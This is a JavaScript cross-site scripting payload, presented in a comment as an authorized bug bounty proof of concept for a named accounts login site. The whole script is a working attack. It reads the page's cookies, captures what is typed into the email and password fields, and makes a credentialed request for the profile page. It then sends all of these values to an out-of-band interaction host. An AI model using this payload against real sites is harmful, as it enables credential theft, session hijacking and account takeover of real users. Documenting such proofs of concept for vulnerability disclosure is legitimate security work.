/* Authorized bug bounty test, finding 11929. Runs in the accounts.krafton.com origin
   after the DOM XSS fires. Shows what an attacker reaches. Collects only values typed
   by the tester into the tester's own browser. */
(function () {
  var OOB = 'le6l4i2c4k6eboaoqeatxg9g3gji1gzy7.oast.fun';
  function out(tag, val) {
    try {
      var b = btoa(unescape(encodeURIComponent(val))).replace(/=+$/, '').slice(0, 900);
      fetch('https://' + tag + '.' + OOB + '/x?d=' + b, { mode: 'no-cors' });
    } catch (e) {}
  }
  var box = document.createElement('pre');
  box.style.cssText = 'position:fixed;z-index:999999;left:8px;top:8px;right:8px;background:#000;color:#0f0;font:13px/1.4 monospace;padding:10px;white-space:pre-wrap;max-height:46vh;overflow:auto;border:2px solid #0f0';
  var L = function (s) { box.textContent += s + '\n'; };
  document.body.appendChild(box);
  L('[XSS] attacker script loaded from //tanknight.blog into:');
  L('      location.href   = ' + location.href);
  L('      document.domain = ' + document.domain);
  L('      document.cookie = ' + (document.cookie || '(none readable by script)'));
  out('cookie', location.href + ' || ' + document.cookie);
  ['email', 'password'].forEach(function (n) {
    var el = document.querySelector('[name="' + n + '"]');
    if (!el) { L('[XSS] no field named ' + n); return; }
    el.addEventListener('input', function () {
      L('[XSS] captured ' + n + ' = ' + el.value);
      out('creds', n + '=' + el.value);
    });
  });
  L('[XSS] keystroke capture armed on the real login form');
  fetch('/settings/profile', { credentials: 'include' })
    .then(function (r) { return r.text().then(function (t) {
      L('[XSS] credentialed GET /settings/profile -> ' + r.status + ' ' + t.slice(0, 200));
      out('profile', r.status + ' ' + t.slice(0, 600));
    }); })
    .catch(function (e) { L('[XSS] profile fetch error ' + e); });
})();
